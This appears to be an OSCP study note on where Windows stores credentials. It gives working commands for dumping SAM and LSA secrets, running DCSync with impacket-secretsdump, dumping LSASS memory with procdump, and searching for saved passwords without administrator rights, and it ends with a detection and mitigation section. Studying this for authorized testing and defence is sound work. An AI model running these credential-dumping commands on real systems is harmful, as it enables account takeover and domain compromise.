---
lang: en
title: "Where Windows keeps credentials: SAM, LSASS and NTDS"
date: 2026-12-27 09:50:00 +0100
categories: [OSCP Notes, Passwords]
tags: [oscp, windows, credentials, active-directory]
description: "What each store contains, the rights it takes to read it, and what you can really do with what comes out."
---

## When to use this

After getting local administrator rights on a Windows machine, or domain rights that allow replication. The last section needs no privilege and comes first when you only have a standard account.

## Quick commands

From your machine, with an administrator account:

```bash
nxc smb 10.10.10.10 -u admin -H <NT_HASH> --local-auth --sam
nxc smb 10.10.10.10 -u admin -H <NT_HASH> --local-auth --lsa
impacket-secretsdump corp.local/admin:'password'@10.10.10.10
```

From a shell on the target, save the registry hives:

```bat
reg.exe save hklm\sam C:\Windows\Temp\sam.save
reg.exe save hklm\system C:\Windows\Temp\system.save
reg.exe save hklm\security C:\Windows\Temp\security.save
```

Then read them offline:

```bash
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL
```

## How it works

| Store | Contains | Rights needed |
|---|---|---|
| `SAM` + `SYSTEM` | NT hashes of **local** accounts | local administrator |
| `SECURITY` + `SYSTEM` | service passwords, machine account, cached domain logons | local administrator |
| `LSASS` memory | secrets of accounts **currently logged on** | administrator with `SeDebugPrivilege` |
| `NTDS.dit` | hashes of **every domain account** | replication rights, or administrator on a domain controller |

`SYSTEM` appears twice because it holds the key that decrypts the other two.

### What you can do with each result

| Result | Pass-the-hash | Crack |
|---|---|---|
| NT hash | yes | yes, fast |
| DCC2, cached logon | **no** | yes, but slow |
| Service password (`_SC_...`) | already in clear | not needed |
| Machine account (`HOST$`) | yes | no, it is random |

### The domain

With replication rights, no need to touch the domain controller's disk: the tool asks for the data as another controller would (DCSync).

```bash
impacket-secretsdump -just-dc-ntlm corp.local/admin:'password'@dc01.corp.local
impacket-secretsdump -just-dc-user krbtgt corp.local/admin:'password'@dc01.corp.local
```

### LSASS

```bat
procdump64.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp
```

```bash
pypykatz lsa minidump lsass.dmp
```

It is the most watched process on Windows. Any modern antivirus reacts to this dump, and LSA protection or Credential Guard may block it or leave nothing useful. Try the registry first.

### Without administrator rights

```bat
cmdkey /list
dir /a %APPDATA%\Microsoft\Credentials
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
findstr /si /m "password" C:\inetpub\*.config C:\Users\*.txt C:\Users\*.ps1
```

If `cmdkey` lists a saved account, `runas /savecred /user:CORP\admin cmd.exe` uses it without asking for the password.

## Common mistakes

- **A valid local administrator, access denied.** Over the network, UAC filters local administrators other than the built-in one (RID 500), unless `LocalAccountTokenFilterPolicy` is set. Domain accounts are not concerned.
- **Forgetting `--local-auth`.** Without it, the name is looked up in the domain.
- **Taking `aad3b435b51404eeaad3b435b51404ee` for a password.** It is the empty LM hash. Only the second part matters.
- **Leaving hive copies on disk.** Delete them, and record their location.

## Detection and mitigation

- Use Windows LAPS so that every machine has its own local administrator password: one dump no longer opens the others.
- Do not log on to workstations with domain administrator accounts. Put these accounts in `Protected Users`.
- Enable LSA protection and Credential Guard.
- Alert on `reg save` of these hives, on access to `lsass.exe` (Sysmon event 10), and on event 4662 with replication rights from anything that is not a domain controller.

## References

- [Windows LAPS (Microsoft)](https://learn.microsoft.com/windows-server/identity/laps/laps-overview)
- [Credential Guard (Microsoft)](https://learn.microsoft.com/windows/security/identity-protection/credential-guard/)
- [MITRE ATT&CK T1003: OS Credential Dumping](https://attack.mitre.org/techniques/T1003/)
